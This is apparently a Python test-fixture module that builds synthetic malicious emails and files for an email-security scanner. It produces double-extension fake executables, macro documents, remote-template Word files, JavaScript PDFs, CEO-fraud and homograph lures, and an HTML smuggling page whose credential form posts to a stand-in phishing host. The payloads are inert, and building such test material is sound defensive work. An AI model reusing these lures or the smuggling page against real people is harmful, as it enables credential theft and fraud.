"""Builders for synthetic test emails and files.

All payloads are inert: executables are just an ``MZ`` header followed by zeros, macros are
an empty ``vbaProject.bin`` marker, and "encrypted" archives only carry the encryption flag.
"""

from __future__ import annotations

import base64
import io
import random
import zipfile
import zlib
from datetime import UTC, datetime
from email.message import EmailMessage
from email.utils import format_datetime

DATE = format_datetime(datetime(2026, 11, 30, 10, 0, 0, tzinfo=UTC))


def base_message(subject: str, from_: str, to: str = "employee@example.org", **headers: str) -> EmailMessage:
    msg = EmailMessage()
    msg["From"] = from_
    msg["To"] = to
    msg["Subject"] = subject
    msg["Date"] = DATE
    msg["Message-ID"] = "<test-123@example.net>"
    for name, value in headers.items():
        msg[name.replace("_", "-")] = value
    return msg


# ---------------------------------------------------------------------------- files
def fake_exe() -> bytes:
    return b"MZ" + b"\x90\x00" * 64 + b"\x00" * 256


def zip_bytes(entries: dict[str, bytes], encrypted: bool = False) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, data in entries.items():
            info = zipfile.ZipInfo(name, date_time=(2026, 11, 30, 10, 0, 0))
            info.compress_type = zipfile.ZIP_DEFLATED
            zf.writestr(info, data)
    raw = bytearray(buf.getvalue())
    if encrypted:
        # zipfile resets flag bits when writing, so set the "encrypted" bit afterwards in the local
        # (+6) and central-directory (+8) headers. Content is NOT actually encrypted.
        for signature, offset in ((b"PK", 6), (b"PK", 8)):
            pos = raw.find(signature)
            while pos != -1:
                raw[pos + offset] |= 0x01
                pos = raw.find(signature, pos + 4)
    return bytes(raw)


def docm_bytes() -> bytes:
    return zip_bytes({
        "[Content_Types].xml": b'<?xml version="1.0"?><Types/>',
        "word/document.xml": b"<w:document/>",
        "word/vbaProject.bin": b"\x00" * 32,
        "word/_rels/document.xml.rels": b'<?xml version="1.0"?><Relationships/>',
    })


def docx_remote_template_bytes() -> bytes:
    rels = (b'<?xml version="1.0"?><Relationships><Relationship Id="rId1" '
            b'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
            b'Target="http://198.51.100.7/template.dotm" TargetMode="External"/></Relationships>')
    return zip_bytes({
        "[Content_Types].xml": b'<?xml version="1.0"?><Types/>',
        "word/document.xml": b"<w:document/>",
        "word/_rels/settings.xml.rels": rels,
    })


def pdf_bytes(javascript: bool = True, uri: str = "http://login-verify.example.top/secure", compressed_uri: bool = True) -> bytes:
    objects = [b"1 0 obj << /Type /Catalog /Pages 2 0 R"]
    if javascript:
        objects[0] += b" /OpenAction << /S /JavaScript /JS (app.alert\\('hi'\\)) >>"
    objects[0] += b" >> endobj"
    objects.append(b"2 0 obj << /Type /Pages /Kids [] /Count 0 >> endobj")
    body = b"%PDF-1.7\n" + b"\n".join(objects) + b"\n"
    link = b"<< /Type /Annot /Subtype /Link /A << /S /URI /URI (" + uri.encode() + b") >> >>"
    if compressed_uri:
        stream = zlib.compress(link)
        body += b"3 0 obj << /Length %d /Filter /FlateDecode >>\nstream\n" % len(stream) + stream + b"\nendstream\nendobj\n"
    else:
        body += b"3 0 obj " + link + b" endobj\n"
    return body + b"trailer << /Root 1 0 R >>\n%%EOF\n"


def html_smuggling_page() -> bytes:
    blob = base64.b64encode(fake_exe() * 40).decode()
    return f"""<!DOCTYPE html><html><head><title>Secure Document</title></head><body>
<form action="https://collect.example-phish.top/post.php" method="post">
<input type="email" name="u"><input type="password" name="p"><button>Sign in to view document</button></form>
<script>var d = atob("{blob}"); var b = new Blob([d]); var a = document.createElement('a');
a.href = URL.createObjectURL(b); a.download = "invoice.iso"; a.click();</script></body></html>""".encode()


# ---------------------------------------------------------------------------- emails
def malware_attachment_email() -> bytes:
    msg = base_message("Invoice #44821 overdue", '"Accounts Payable" <billing@invoices-portal.example.net>')
    msg.set_content("Hello,\n\nPlease find the overdue invoice attached. Kindly process the payment today.\n"
                    "The archive password is: 4821\n\nOpen the attached document and click Enable Content.\n")
    msg.add_attachment(fake_exe(), maintype="application", subtype="octet-stream", filename="Invoice_44821.pdf.exe")
    msg.add_attachment(zip_bytes({"Invoice_44821.js": b"WScript.Echo('x');"}, encrypted=True),
                       maintype="application", subtype="zip", filename="Invoice_44821.zip")
    msg.add_attachment(docm_bytes(), maintype="application", subtype="vnd.ms-word.document.macroEnabled.12",
                       filename="Payment_Details.docm")
    msg.add_attachment(pdf_bytes(), maintype="application", subtype="pdf", filename="Statement.pdf")
    msg.add_attachment(fake_exe(), maintype="application", subtype="pdf", filename="Receipt.pdf")
    return msg.as_bytes()


def html_smuggling_email() -> bytes:
    msg = base_message("Shared document: Q4 Payroll.html", '"Microsoft SharePoint" <no-reply@sharepoint-docs.example.top>')
    msg.set_content("A document has been shared with you. Open the attachment and sign in to view it.")
    msg.add_attachment(html_smuggling_page(), maintype="text", subtype="html", filename="Q4_Payroll.html")
    return msg.as_bytes()


def bec_email() -> bytes:
    msg = base_message("Quick request", '"Jordan Blake (CEO)" <jordan.blake.office@gmail.com>',
                       Reply_To="jordan.blake.ceo@outlook.com")
    msg.set_content("Hi,\n\nAre you available? I need you to process a wire transfer to a new vendor today. "
                    "Their bank details have changed, I will send them shortly.\n"
                    "Keep this confidential for now, I'm in a meeting.\n\nJordan\nSent from my iPhone")
    return msg.as_bytes()


def homograph_email() -> bytes:
    msg = base_message("Unusual sign-in activity", '"Apple Support" <support@xn--80ak6aa92e.com>')
    msg.add_alternative(
        '<html><body><p>We detected unusual sign-in activity. Verify your Apple ID within 24 hours.</p>'
        '<a href="https://xn--80ak6aa92e.com/verify">https://appleid.apple.com</a>'
        '<a href="https://nam12.safelinks.protection.outlook.com/?url=http%3A%2F%2F198.51.100.23%2Flogin&data=x">Sign in</a>'
        "</body></html>", subtype="html")
    return msg.as_bytes()


def forwarded_report_email(inner: bytes) -> bytes:
    outer = base_message("FW: Is this legit?", "Pat Employee <pat@example.org>", to="security@example.org")
    outer.set_content("Hi team, I received the attached email. Can you check it?\n\nThanks, Pat")
    from email import message_from_bytes, policy

    outer.add_attachment(message_from_bytes(inner, policy=policy.default))
    return outer.as_bytes()


def nested_multipart_email(depth: int) -> bytes:
    boundary_parts = []
    for i in range(depth):
        boundary_parts.append(f'Content-Type: multipart/mixed; boundary="b{i}"\r\n\r\n--b{i}\r\n')
    closing = "".join(f"\r\n--b{i}--\r\n" for i in reversed(range(depth)))
    body = "".join(boundary_parts) + "Content-Type: text/plain\r\n\r\nhello" + closing
    return ("From: a@example.com\r\nTo: b@example.com\r\nSubject: nested\r\nMIME-Version: 1.0\r\n" + body).encode()


# ---------------------------------------------------------------------------- tiny RSA (tests only)
def _is_probable_prime(n: int, rounds: int = 24) -> bool:
    if n < 2:
        return False
    for p in (2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37):
        if n % p == 0:
            return n == p
    d, r = n - 1, 0
    while d % 2 == 0:
        d //= 2
        r += 1
    rng = random.Random(n)
    for _ in range(rounds):
        a = rng.randrange(2, n - 2)
        x = pow(a, d, n)
        if x in (1, n - 1):
            continue
        for _ in range(r - 1):
            x = pow(x, 2, n)
            if x == n - 1:
                break
        else:
            return False
    return True


def _prime(bits: int, rng: random.Random) -> int:
    while True:
        candidate = rng.getrandbits(bits) | (3 << (bits - 2)) | 1  # top two bits set -> n has full length
        if _is_probable_prime(candidate):
            return candidate


def _der_len(n: int) -> bytes:
    if n < 0x80:
        return bytes([n])
    raw = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(raw)]) + raw


def _der_int(v: int) -> bytes:
    raw = v.to_bytes(max(1, (v.bit_length() + 8) // 8), "big")
    return b"\x02" + _der_len(len(raw)) + raw


def _der_seq(*items: bytes) -> bytes:
    body = b"".join(items)
    return b"\x30" + _der_len(len(body)) + body


def make_rsa_keypair(bits: int = 1024, seed: int = 1234) -> tuple[bytes, str]:
    """Deterministic *test-only* RSA key: returns (PKCS#1 PEM private key, base64 SPKI public key)."""
    rng = random.Random(seed)
    e = 65537
    while True:
        p, q = _prime(bits // 2, rng), _prime(bits // 2, rng)
        phi = (p - 1) * (q - 1)
        if p != q and phi % e:
            break
    n, d = p * q, pow(e, -1, (p - 1) * (q - 1))
    private = _der_seq(_der_int(0), _der_int(n), _der_int(e), _der_int(d), _der_int(p), _der_int(q),
                       _der_int(d % (p - 1)), _der_int(d % (q - 1)), _der_int(pow(q, -1, p)))
    b64 = base64.encodebytes(private).decode().replace("\n", "")
    pem = "-----BEGIN RSA PRIVATE KEY-----\n" + "\n".join(b64[i:i + 64] for i in range(0, len(b64), 64))
    pem += "\n-----END RSA PRIVATE KEY-----\n"
    rsa_public = _der_seq(_der_int(n), _der_int(e))
    algorithm = _der_seq(b"\x06\x09\x2a\x86\x48\x86\xf7\x0d\x01\x01\x01", b"\x05\x00")
    spki = _der_seq(algorithm, b"\x03" + _der_len(len(rsa_public) + 1) + b"\x00" + rsa_public)
    return pem.encode(), base64.b64encode(spki).decode()
